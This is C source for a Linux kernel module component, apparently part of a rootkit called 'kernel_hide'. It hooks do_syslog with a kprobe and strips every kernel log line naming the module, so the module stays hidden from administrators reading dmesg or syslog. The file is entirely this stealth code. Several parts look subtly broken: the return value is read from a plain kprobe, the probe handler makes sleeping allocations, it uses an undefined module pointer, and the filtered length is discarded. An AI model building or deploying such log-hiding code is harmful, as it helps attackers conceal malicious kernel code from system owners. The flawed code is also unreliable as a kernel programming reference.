#include "hide_module.h"
#include <linux/kprobes.h>
#include <linux/syslog.h>
#include <linux/printk.h>
#include <linux/slab.h>

static struct kprobe syslog_kprobe;
static bool logs_hidden = false;
static char *module_name_filter = NULL;

static int syslog_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
    int type = (int)regs->di;
    char __user *buf = (char __user *)regs->si;
    int len = (int)regs->dx;
    
    if (!logs_hidden || !module_name_filter || type != SYSLOG_ACTION_READ_ALL &&
        type != SYSLOG_ACTION_READ_CLEAR && type != SYSLOG_ACTION_READ)
        return 0;
    
    return 0;
}

static int syslog_post_handler(struct kprobe *p, struct pt_regs *regs, unsigned long flags)
{
    int type = (int)regs->di;
    char __user *buf = (char __user *)regs->si;
    int len = (int)regs->dx;
    long ret = regs_return_value(regs);
    char *kbuf;
    char *filtered;
    int filtered_len;
    
    if (!logs_hidden || !module_name_filter || ret <= 0)
        return 0;
    
    if (type != SYSLOG_ACTION_READ_ALL && type != SYSLOG_ACTION_READ_CLEAR && type != SYSLOG_ACTION_READ)
        return 0;
    
    kbuf = kmalloc(ret + 1, GFP_KERNEL);
    if (!kbuf)
        return 0;
    
    if (copy_from_user(kbuf, buf, ret)) {
        kfree(kbuf);
        return 0;
    }
    kbuf[ret] = '\0';
    
    filtered = kzalloc(ret + 1, GFP_KERNEL);
    if (!filtered) {
        kfree(kbuf);
        return 0;
    }
    
    filtered_len = filter_log_lines(kbuf, filtered, ret, module_name_filter);
    
    if (filtered_len != ret) {
        if (copy_to_user(buf, filtered, filtered_len)) {
        }
    }
    
    kfree(kbuf);
    kfree(filtered);
    
    return 0;
}

int filter_log_lines(const char *input, char *output, int len, const char *filter)
{
    const char *line_start = input;
    const char *line_end;
    char *out_ptr = output;
    int remaining = len;
    int written = 0;
    
    while (line_start < input + len && remaining > 0) {
        line_end = memchr(line_start, '\n', input + len - line_start);
        if (!line_end)
            line_end = input + len;
        else
            line_end++;
        
        int line_len = line_end - line_start;
        
        if (strstr(line_start, filter) == NULL) {
            if (line_len <= remaining) {
                memcpy(out_ptr, line_start, line_len);
                out_ptr += line_len;
                written += line_len;
                remaining -= line_len;
            }
        }
        
        line_start = line_end;
    }
    
    return written;
}

int hide_module_logs(void)
{
    struct module *mod = this_module_ptr;
    int ret;
    
    if (!mod || logs_hidden)
        return 0;
    
    module_name_filter = kstrdup(mod->name, GFP_KERNEL);
    if (!module_name_filter)
        return -ENOMEM;
    
    syslog_kprobe.symbol_name = "do_syslog";
    syslog_kprobe.pre_handler = syslog_pre_handler;
    syslog_kprobe.post_handler = syslog_post_handler;
    
    ret = register_kprobe(&syslog_kprobe);
    if (ret < 0) {
        pr_err("kernel_hide: Failed to register kprobe on do_syslog: %d\n", ret);
        kfree(module_name_filter);
        module_name_filter = NULL;
        return ret;
    }
    
    logs_hidden = true;
    pr_info("kernel_hide: Kernel log filtering enabled for module: %s\n", module_name_filter);
    
    return 0;
}

void restore_module_logs(void)
{
    if (!logs_hidden)
        return;
    
    unregister_kprobe(&syslog_kprobe);
    
    if (module_name_filter) {
        kfree(module_name_filter);
        module_name_filter = NULL;
    }
    
    logs_hidden = false;
    pr_info("kernel_hide: Kernel log filtering disabled\n");
}